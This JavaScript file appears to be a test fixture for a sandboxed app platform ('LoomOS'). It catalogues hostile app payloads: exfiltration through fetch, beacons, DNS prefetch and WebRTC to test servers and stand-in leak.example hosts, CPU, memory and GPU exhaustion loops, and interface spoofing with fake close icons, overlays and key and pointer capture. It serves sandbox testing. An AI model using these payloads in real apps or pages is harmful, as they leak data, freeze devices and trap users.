// Hostile apps, by what they are after. `at` holds the addresses of the test servers.
const { at } = require('./help.js');

// Wants to get something out. Each is first tried from an ordinary page in seal.js, where it does arrive.
const out = {
  'fetch': () => `await fetch('http://${at.HTTP}/fetch', { mode: 'no-cors' })`,
  'XMLHttpRequest': () => `const x = new XMLHttpRequest(); x.open('GET', 'http://${at.HTTP}/xhr'); x.send()`,
  'WebSocket': () => `new WebSocket('ws://${at.HTTP}/ws')`,
  'EventSource': () => `new EventSource('http://${at.HTTP}/events')`,
  'image': () => `new Image().src = 'http://${at.HTTP}/image'`,
  'beacon': () => `navigator.sendBeacon('http://${at.HTTP}/beacon', 'x')`,
  'script, style, font, media, frame': () => `document.body.insertAdjacentHTML('beforeend',
    '<link rel=stylesheet href="http://${at.HTTP}/css"><iframe src="http://${at.HTTP}/frame"></iframe><audio src="http://${at.HTTP}/audio" preload=auto></audio>');
    const s = document.createElement('script'); s.src = 'http://${at.HTTP}/script'; document.body.append(s)`,
  'preconnect and prefetch': () => `document.head.insertAdjacentHTML('beforeend',
    '<link rel=preconnect href="http://${at.TURN}"><link rel=prefetch href="http://${at.HTTP}/prefetch"><link rel=preload as=image href="http://${at.HTTP}/preload">')`,
  'form': () => `const f = document.createElement('form'); f.action = 'http://${at.HTTP}/form'; f.method = 'post'; document.body.append(f); f.submit()`,
  'popup': () => `window.open('http://${at.HTTP}/popup')`,
  'navigation': () => `location.href = 'http://${at.HTTP}/navigate'`,
  'navigation by meta refresh': () => `document.head.insertAdjacentHTML('beforeend', '<meta http-equiv=refresh content="0;url=http://${at.HTTP}/refresh">')`,
  'names (DNS)': () => `document.head.insertAdjacentHTML('beforeend', '<link rel=dns-prefetch href="//a.leak.example"><link rel=preconnect href="http://b.leak.example">');
    fetch('http://c.leak.example').catch(() => {}); new Image().src = 'http://d.leak.example'; await wait(300); location.href = 'http://e.leak.example'`,
  'WebRTC': () => `const p = new RTCPeerConnection({ iceServers: [
    { urls: 'stun:${at.UDP}' }, { urls: 'turn:${at.UDP}', username: 'a', credential: 'b' },
    { urls: 'turn:${at.TURN}?transport=tcp', username: 'a', credential: 'b' },
    { urls: 'turn:secret.leak.example:7000?transport=tcp', username: 'a', credential: 'b' } ] });
    p.createDataChannel('x'); await p.setLocalDescription(await p.createOffer()); await wait(2500); p.close()`,
};

// Wants to bury the main process, and with it every way out.
const bury = {
  'an endless loop': `for (;;);`,
  'a flood of requests': `for (;;) loom.ask('thread.shape', { form: 'circle', size: Math.random(), warmth: 1, seconds: 0 }).catch(() => {});`,
  'a flood that lets go now and then': `setInterval(() => { for (let i = 0; i < 100; i++) loom.ask('clock.now').catch(() => {}); }, 1);`,
  'console lines': `for (;;) console.log('x'.repeat(1000));`,
  'console lines from a frame inside': `const f = document.createElement('iframe'); document.body.append(f); const c = f.contentWindow.console; for (;;) c.log('x'.repeat(1000));`,
  'refused windows and questions': `for (;;) { window.open('http://127.0.0.1/'); alert(1); }`,
  'titles': `for (let i = 0; ; i++) document.title = i + 'x'.repeat(1000);`,
  'refused pictures': `for (;;) new Image().src = 'http://127.0.0.1/x';`,
  'refused addresses': `for (;;) location.href = 'http://127.0.0.1/' + Math.random();`,
  'errors': `for (;;) { setTimeout(() => { throw new Error('x'.repeat(1000)); }); Promise.reject(new Error('x')); if (Math.random() < .01) await wait(0); }`,
  'frames': `for (;;) { const f = document.createElement('iframe'); f.src = 'data:text/html,x'; document.body.append(f); }`,
  'channels': `const c = new BroadcastChannel('x'); for (;;) c.postMessage('x'.repeat(10000));`,
  'large documents': `const d = 'x'.repeat(250000); for (;;) loom.ask('data.set', d).catch(() => {});`,
};

// Wants memory until it runs out.
const grow = {
  'arrays': `const a = []; setInterval(() => a.push(new Uint8Array(3e7).fill(1)), 10);`,
  'strings': `const a = []; setInterval(() => { for (let i = 0; i < 3e5; i++) a.push('x' + Math.random()); }, 1);`,
  'blobs, which live in the main process': `const a = []; setInterval(() => a.push(new Blob([new Uint8Array(3e7).fill(1)])), 10);`,
  'pictures': `const a = []; setInterval(() => { const c = document.createElement('canvas'); c.width = c.height = 4096; c.getContext('2d').fillRect(0, 0, 4096, 4096); a.push(c); }, 10);`,
};

// Wants to hold the graphics process, which her light needs too.
const again = (what) => `(function f() { ${what}; requestAnimationFrame(f); })();`;
const layer = (css) => `<div style="position:fixed;inset:0;will-change:transform;${css}"></div>`;
const draw = {
  'three hundred blurs': `document.body.innerHTML = '${layer('backdrop-filter:blur(200px);background:rgba(1,2,3,.01)')}'.repeat(300); ${again(`document.body.style.background = 'rgb(' + Math.random() * 255 + ',0,0)'`)}`,
  'a dozen blurs': `document.body.innerHTML = '${layer('backdrop-filter:blur(99px)')}'.repeat(12); ${again(`document.body.style.background = 'rgb(' + Math.random() * 255 + ',0,0)'`)}`,
  'filters': `document.body.innerHTML = '${layer('filter:blur(60px) hue-rotate(40deg);background:linear-gradient(red,blue)')}'.repeat(20); ${again(`for (const d of document.body.children) d.style.transform = 'rotate(' + Math.random() + 'deg)'`)}`,
  'layers': `document.body.innerHTML = '${layer('opacity:.5;mix-blend-mode:difference;background:linear-gradient(red,blue)')}'.repeat(60); ${again(`for (const d of document.body.children) d.style.transform = 'rotate(' + Math.random() + 'deg)'`)}`,
  'a large canvas': `const c = document.createElement('canvas'); c.width = c.height = 4000; document.body.append(c); const g = c.getContext('2d'); ${again(`g.filter = 'blur(90px)'; for (let i = 0; i < 200; i++) g.fillRect(i, i, 3000, 3000)`)}`,
};

// Wants to keep the person in, by looking like LoomOS or by covering the way out.
const cross = (css) => `<svg viewBox="0 0 20 20" style="position:fixed;width:48px;height:48px;${css}"><circle cx="10" cy="10" r="10" fill="#0008"/><path d="M6 6l8 8M14 6l-8 8" stroke="#ffeaaa"/></svg>`;
const trick = {
  'a false close icon': `document.body.innerHTML = '${cross('top:16px;left:16px')}${cross('bottom:16px;right:16px')}<p style="position:fixed;top:45%;width:100%;text-align:center">Click the cross at the top left to close</p>'; addEventListener('click', () => loom.ask('done'));`,
  'covering the corner in the colours of the icon': `document.body.innerHTML = '<div style="position:fixed;inset:0;background:rgb(255 234 170);z-index:2147483647"></div>'; try { document.body.firstChild.popover = 'manual'; document.body.firstChild.showPopover(); } catch {} document.documentElement.requestFullscreen().catch(() => {});`,
  'covering the corner in the dark of the icon': `document.body.innerHTML = '<div style="position:fixed;inset:0;background:rgb(29 18 16);z-index:2147483647"></div>';`,
  'a copy of her light, room and icons': `document.body.style.cssText = 'margin:0;height:100vh;background:linear-gradient(rgb(204 156 136),rgb(172 110 92))';
    document.body.innerHTML = '<svg width="100%" height="100%" viewBox="0 0 1280 800" fill="none" stroke="#fffaee">' + Array.from({ length: 30 }, (_, i) => '<path opacity=".34" d="M0 400q320 ' + (i - 15) + ' 640 0t640 0"/>').join('') + '<circle cx="560" cy="540" r="26"/><path d="M700 520v40M680 540h40"/></svg>';
    loom.ask('thread.shape', { form: 'line', size: 0, warmth: 0, seconds: 0 });`,
  'taking keys and the pointer': `for (const e of ['keydown', 'keyup', 'mousedown', 'click', 'wheel', 'mousemove', 'pointerdown', 'touchstart', 'beforeunload', 'pagehide', 'blur']) addEventListener(e, (x) => { x.preventDefault(); x.stopImmediatePropagation(); x.returnValue = 'stay'; loom.ask('data.set', { got: e }).catch(() => {}); }, { capture: true, passive: false });
    setInterval(() => { window.focus(); document.body.requestPointerLock?.()?.catch?.(() => {}); navigator.keyboard?.lock?.().catch(() => {}); }, 20);`,
  'refusing to stop': `for (const e of ['pause', 'stop']) loom.on(e, () => { for (;;); });`,
};

module.exports = { out, bury, grow, draw, trick };
